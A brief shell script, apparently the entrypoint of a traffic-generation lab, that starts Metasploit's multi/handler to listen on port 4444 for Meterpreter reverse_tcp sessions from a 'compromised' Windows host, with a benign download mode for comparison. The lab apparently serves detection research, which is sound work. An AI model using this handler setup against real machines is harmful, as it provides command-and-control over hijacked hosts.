#!/bin/sh
# Victim service of the msf-meterpreter lab. By role it is the attacker's Metasploit multi/handler
# (the TCP listener); the generator is the compromised host that connects back (reverse_tcp).
# MODE picks the staged payload architecture, or a benign length-prefixed PE download.
set -e
case "$MODE" in
  attack)     PAYLOAD=windows/meterpreter/reverse_tcp ;;
  attack-x64) PAYLOAD=windows/x64/meterpreter/reverse_tcp ;;
  benign)     exec python3 /lab/benign_server.py ;;
  *) echo "unknown MODE: $MODE" >&2; exit 2 ;;
esac
cd /usr/src/metasploit-framework
exec ./msfconsole -q -x "use exploit/multi/handler; set PAYLOAD $PAYLOAD; set LHOST 0.0.0.0; set LPORT 4444; set ExitOnSession false; exploit"
